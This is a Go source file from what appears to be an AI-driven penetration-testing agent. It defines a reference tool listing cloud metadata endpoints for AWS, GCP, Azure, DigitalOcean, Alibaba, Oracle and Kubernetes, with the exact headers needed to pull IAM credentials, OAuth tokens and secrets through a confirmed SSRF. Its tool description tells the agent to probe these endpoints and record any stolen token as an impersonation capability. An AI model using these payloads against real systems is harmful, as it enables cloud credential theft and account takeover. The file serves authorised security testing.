package agent

import (
	"context"
	"encoding/json"

	actool "github.com/Autumn-27/norma/tool"
)

// Ported from Decepticon (github.com/BitterSecurity/Decepticon) tools/cloud/metadata.py,
// Apache-2.0. Cloud metadata endpoint catalogue: every endpoint worth hitting
// once an SSRF is confirmed. Offline knowledge tool — it sends nothing; the
// agent executes the probes with RawHTTP (the task target gate still applies
// to every real request).

type metadataEndpoint struct {
	Provider string            `json:"provider"`
	URL      string            `json:"url"`
	Method   string            `json:"method,omitempty"`
	Headers  map[string]string `json:"headers,omitempty"`
	Yields   string            `json:"yields"`
	Notes    string            `json:"notes,omitempty"`
}

var metadataEndpoints = []metadataEndpoint{
	{
		Provider: "aws",
		URL:      "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		Yields:   "IAM role name (v1)",
		Notes:    "IMDSv1 — often blocked. Redirect chains sometimes bypass IMDSv2.",
	},
	{
		Provider: "aws",
		URL:      "http://169.254.169.254/latest/api/token",
		Method:   "PUT",
		Headers:  map[string]string{"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
		Yields:   "IMDSv2 session token",
	},
	{
		Provider: "aws",
		URL:      "http://169.254.169.254/latest/user-data",
		Yields:   "EC2 user-data (often contains boot secrets)",
	},
	{
		Provider: "gcp",
		URL:      "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
		Headers:  map[string]string{"Metadata-Flavor": "Google"},
		Yields:   "Service account OAuth2 token",
	},
	{
		Provider: "gcp",
		URL:      "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true",
		Headers:  map[string]string{"Metadata-Flavor": "Google"},
		Yields:   "Instance attributes (startup scripts, env)",
	},
	{
		Provider: "azure",
		URL:      "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
		Headers:  map[string]string{"Metadata": "true"},
		Yields:   "Managed identity token (ARM)",
	},
	{
		Provider: "azure",
		URL:      "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
		Headers:  map[string]string{"Metadata": "true"},
		Yields:   "Instance compute metadata",
	},
	{
		Provider: "digitalocean",
		URL:      "http://169.254.169.254/metadata/v1/",
		Yields:   "Droplet metadata root",
	},
	{
		Provider: "alibaba",
		URL:      "http://100.100.100.200/latest/meta-data/",
		Yields:   "Alibaba ECS metadata",
	},
	{
		Provider: "oracle",
		URL:      "http://169.254.169.254/opc/v1/instance/",
		Headers:  map[string]string{"Authorization": "Bearer Oracle"},
		Yields:   "OCI instance metadata",
	},
	{
		Provider: "kubernetes",
		URL:      "https://kubernetes.default.svc/api/v1/namespaces/default/secrets",
		Yields:   "Namespace secret list (if SA token is mounted)",
	},
}

func (t *ToolSet) metadataEndpointsTool() actool.CoreTool {
	return readTool("metadata_endpoints",
		"Cloud metadata endpoint catalogue for confirmed-SSRF pivots (AWS IMDSv1/v2, GCP, Azure managed identity, DigitalOcean, Alibaba, Oracle, Kubernetes SA). Reference only — it sends nothing: run each probe yourself with RawHTTP through the SSRF primitive (the task target gate decides whether metadata addresses are reachable), and treat any returned token/secret as a capability to record via record_capability. Include the exact headers shown — GCP/Azure/Oracle answer only with them.",
		obj(map[string]any{
			"provider": map[string]any{"type": "string", "description": "optional filter: aws | gcp | azure | digitalocean | alibaba | oracle | kubernetes"},
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var input struct {
				Provider string `json:"provider"`
			}
			_ = json.Unmarshal(in, &input)
			out := metadataEndpoints
			if input.Provider != "" {
				out = out[:0]
				for _, e := range metadataEndpoints {
					if e.Provider == input.Provider {
						out = append(out, e)
					}
				}
			}
			b, err := json.Marshal(map[string]any{
				"note":  "reference catalogue; probes run through RawHTTP under the task target gate — a successful token fetch is a record_capability grant (actor=SSRF primitive, action=assume/impersonate, object=the role/SA)",
				"count": len(out),
				"endpoints": out,
			})
			if err != nil {
				return actool.Errorf("metadata_endpoints: could not encode result"), nil
			}
			env := newDataEnvelope()
			return actool.Text(env.intro() + "\n\n" + env.wrap("metadata_endpoints", string(b))), nil
		})
}
